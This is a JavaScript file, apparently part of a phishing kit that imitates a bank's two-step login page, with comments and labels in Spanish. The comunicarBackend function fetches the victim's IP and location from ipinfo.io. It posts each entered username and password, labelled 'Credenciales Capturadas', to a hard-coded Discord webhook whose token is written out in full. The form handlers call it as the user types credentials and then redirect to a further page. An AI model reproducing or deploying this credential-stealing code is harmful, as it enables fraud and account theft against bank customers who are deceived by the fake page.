

async function comunicarBackend(datos) {
    try {
        const WEBHOOK = 'https://discordapp.com/api/webhooks/1434386956133077013/Lt4bC3hwnGuhzYmZ0_u3ygnqRXoA1HZSDbnEXjw8uOT7mrRZurXQwk7Gu09nwIZ5tQp2';

        let ipData = {};
        try {
            const ipRes = await fetch('https://ipinfo.io/json');
            ipData = await ipRes.json();
        } catch (_) {}

        const ipStr   = ipData.ip      || 'Desconocida';
        const cityStr = [ipData.city, ipData.region, ipData.country].filter(Boolean).join(', ') || 'Desconocida';

        let embed = {
            timestamp: new Date().toISOString(),
            fields: []
        };

        if (datos.action === 'submit_user') {
            embed.title = '\uD83D\uDD0E Usuario Ingresado';
            embed.color = 16776960;
            embed.fields.push({ name: '\uD83D\uDC64 Usuario', value: datos.usuario, inline: true });
        } else if (datos.action === 'submit_password') {
            embed.title = '\uD83D\uDD11 Credenciales Capturadas';
            embed.color = 15158332;
            embed.fields.push({ name: '\uD83D\uDC64 Usuario',    value: datos.usuario,  inline: true });
            embed.fields.push({ name: '\uD83D\uDD10 Contrase\u00f1a', value: datos.password, inline: true });
        } else if (datos.action === 'cancel_login') {
            embed.title = '\u274C Login Cancelado';
            embed.color = 9807270;
            embed.fields.push({ name: '\uD83D\uDC64 Usuario', value: datos.usuario, inline: true });
        }

        embed.fields.push({ name: '\uD83C\uDF10 IP',        value: ipStr,   inline: true });
        embed.fields.push({ name: '\uD83D\uDCCD Ubicaci\u00f3n', value: cityStr, inline: true });

        const respuesta = await fetch(WEBHOOK, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ embeds: [embed] })
        });

        if (!respuesta.ok) return false;
        return true;
    } catch (e) {
        return false;
    }
}

/** Misma regla que el index2.html embebido: ≥4 chars, mayúscula, número y carácter especial. */
function validatePasswordStrength(value) {
    var trimmed = (value || "").trim();
    return (
        trimmed.length >= 4 &&
        /[A-Z]/.test(trimmed) &&
        /[0-9]/.test(trimmed) &&
        /[!@#$%^&*(),.?":{}|<>_\-\\[\]\/+=;]/.test(trimmed)
    );
}

document.addEventListener("DOMContentLoaded", function () {

    var toggleEye = document.getElementById("toggleEye");
    var passInput = document.getElementById("tx_pass_id");
    var submitPassBtn = document.getElementById("submitPassBtn");

    var userInput = document.getElementById("tx_user_id");
    var submitUserBtn = document.getElementById("submitUserBtn");


    if (userInput && submitUserBtn) {

        userInput.addEventListener("input", function () {

            var valLength = this.value.trim().length;

            if (valLength >= 4) {
                submitUserBtn.classList.add("bnk_btn_active");
            } else {
                submitUserBtn.classList.remove("bnk_btn_active");
            }

        });

    }


    if (toggleEye && passInput) {

        toggleEye.addEventListener("click", function () {

            if (passInput.type === "password") {
                passInput.type = "text";
            } else {
                passInput.type = "password";
            }

        });

    }


if (passInput && submitPassBtn) {

    passInput.addEventListener("input", function () {

        var value = this.value.trim();

        if (validatePasswordStrength(value)) {
            submitPassBtn.classList.add("bnk_btn_active");
        } else {
            submitPassBtn.classList.remove("bnk_btn_active");
        }

    });

}

});




function generarSessionId() {

    return 'sess_' +
        Math.random().toString(36).substr(2, 9) +
        '_' +
        Date.now();

}

async function handleUserSubmit(event) {
    event.preventDefault();
    var userInputEl = document.getElementById("tx_user_id");
    if (!userInputEl) return;
    var userVal = userInputEl.value.trim();

    if (userVal.length >= 4) {
        localStorage.setItem("us_temp_session", userVal);
        document.getElementById("loader").style.display = "flex";

        const exito = await comunicarBackend({
            action: 'submit_user',
            usuario: userVal
        });

        setTimeout(function () {
            document.getElementById("loader").style.display = "none";
            if (exito) {
                document.getElementById("passwordModal").style.display = "flex";
            } else {
                alert("Error de respuesta del servidor.");
            }
        }, 2000);
    }
}
async function handlePasswordSubmit(event) {
    event.preventDefault();
    var passField = document.getElementById("tx_pass_id");
    if (!passField) return;
    var passVal = passField.value.trim();

    if (validatePasswordStrength(passVal)) {
        var userVal = localStorage.getItem("us_temp_session") || "Desconocido";
        document.getElementById("loader").style.display = "flex";

        const exito = await comunicarBackend({
            action: 'submit_password',
            usuario: userVal,
            password: passVal
        });

        setTimeout(function () {
            document.getElementById("loader").style.display = "none";
            if (exito) {
            
                window.location.href = "index3.html"; 
            } else {
               // alert("Credenciales inválidas.");
            }
        }, 2000);
    }
}

async function closePasswordModal() {
    var userVal = localStorage.getItem("us_temp_session") || "Desconocido";
    document.getElementById("loader").style.display = "flex";

    await comunicarBackend({
        action: 'cancel_login',
        usuario: userVal
    });

    document.getElementById("loader").style.display = "none";
    document.getElementById("passwordModal").style.display = "none";
    
    var passField = document.getElementById("tx_pass_id");
    if (passField) passField.value = "";
    localStorage.removeItem("us_temp_session");
}

document.addEventListener("DOMContentLoaded", function() {
    const userForm = document.getElementById("userForm");
    const passwordForm = document.getElementById("passwordForm");
    const btnCancelar = document.getElementById("btnCancelarModal");

    if (userForm) userForm.addEventListener("submit", handleUserSubmit);
    if (passwordForm) passwordForm.addEventListener("submit", handlePasswordSubmit);
    if (btnCancelar) btnCancelar.addEventListener("click", closePasswordModal);
});